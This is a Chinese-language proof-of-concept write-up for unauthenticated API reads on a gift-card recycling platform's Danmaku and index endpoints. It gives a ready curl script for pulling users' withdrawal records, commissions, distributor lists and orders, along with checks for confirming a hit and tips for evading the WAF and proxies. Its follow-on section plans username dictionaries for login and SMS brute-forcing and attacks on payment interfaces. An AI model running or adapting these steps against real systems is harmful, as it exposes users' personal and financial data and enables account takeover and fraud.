# 礼品卡回收平台 Danmaku 系列接口未授权读取（POC）

## 一、原理与前提
站点为 PHP 自研 MVC，路由形如 `/api/<Controller>/<action>`。`Danmaku` 控制器与 `index` 控制器的部分方法
未挂统一鉴权中间件，匿名（无 Cookie / 无 Authorization）即返回业务 JSON。
站点其余控制器（user / Workbench / Message / cs）均正确返回 401，说明是**定向漏挂**。

前提：
- 无需任何账号、Cookie、Token；
- 若本机 DNS 被 fake-ip / 代理劫持，必须绕过代理并直连源站 IP（否则拿到的是 SPA 外壳或 502）。

## 二、复现脚本（bash + curl）
```bash
DOMAIN=e.target82.example.com
IP=203.0.113.150
C="curl -sS --noproxy '*' --resolve $DOMAIN:443:$IP --max-time 15 \
 -H 'User-Agent: Mozilla/5.0' -H 'Accept: */*'"

# 1) 全平台提现流水（真实用户名 + 提现金额）
$C "https://$DOMAIN/api/Danmaku/withdrawals?page=1"
# 2) 分销佣金明细（谁 / 什么商品 / 抽多少）
$C "https://$DOMAIN/api/Danmaku/commissions?page=1"
# 3) 分销商名单与等级（含内部测试号，可作口令验证用户名字典）
$C "https://$DOMAIN/api/Danmaku/distributors?page=1"
# 4) 真实回收订单（订单号 / 用户 / 卡种 / 面额 / 时间）
$C "https://$DOMAIN/api/index/getRandomList"
# 5) 订单量统计
$C "https://$DOMAIN/api/index/getOrderCount"
```

原始请求形如：
```http
GET /api/Danmaku/withdrawals HTTP/1.1
Host: e.target82.example.com
Accept: */*
```
```http
HTTP/1.1 200 OK
Content-Type: application/json

{"code":200,"message":"获取成功","data":[
 {"username":"e1**","amount":"1.00","created_at":"2026-10-17 00:47:15"}
]}
```

## 三、命中判据
1. `code=200` 且 `data` 为非空数组，数组元素含业务字段（username / amount / product_name / commission_amount / level_name / money / add_time）；
2. **对照组必须成立**：
```bash
$C "https://$DOMAIN/api/user/withdrawRecord" # 期望 401 {"code":401,"message":"请先授权登录","errCode":40301}
$C "https://$DOMAIN/api/Workbench/withdrawals"
$C "https://$DOMAIN/api/Message/list"
```
 若对照组也 200 且返回同一份 JSON → 全站无鉴权或 WAF/CDN 统一伪造，结论要改口径；
3. **反缓存验证**：加 `-H "Authorization: Bearer <随机串>"` 仍返回同样 200 业务数据；且把 `page` 从 1 改 2
 后首条记录时间/ID 变化 → 真实动态数据，排除 CDN 静态页误报。

## 四、实测结果（2026-11-08）
- `/api/Danmaku/withdrawals`：30 条，合计 ¥229,469.78，24 个不同用户名；
- `/api/Danmaku/commissions`：30 条，字段 username / product_name（如"京东E卡"）/ commission_amount / created_at；
- `/api/Danmaku/distributors`：分销商 + 等级（"高级分销""钻石分销"），含 `test10xx` 内部测试号；
- `/api/index/getRandomList`：20 条真实订单，字段 id / username / name（卡种）/ money（面额）/ add_time；
- 对照组 user / Workbench / Message 全部 401 + errCode 40301。

## 五、后续利用方向（资金链路侧）
1. 用 withdrawals 的 username 集合 + distributors 名单做登录/短信接口的用户名字典；
2. getRandomList 的订单号与面额 → 交叉对账，估算平台出款规模与清算周期；
3. index/getOrderCount 拉总量，判断流水是否为全量而非抽样；
4. 拿到后台或商户凭证后再打发起接口 / 通道选择 / 限额 / 回调，验证"接口返回成功 ≠ 资金到账"。

## 六、失败排查
- 返回 HTML / SPA 首页 → 走了代理或 Host/SNI 不对，改 `--resolve` 直连；
- `404` → 该实例路径前缀不同，试 `/api/index.php?c=Danmaku&a=withdrawals` 风格；
- `data: []` → 缺分页参数或区间参数，补 `page/limit/start_time/end_time`；
- `403` → UA 或 WAF，补浏览器头并降速到 ≥2s/请求；
- 全站都 200 同体 → 判定为拦截层伪造，不成立。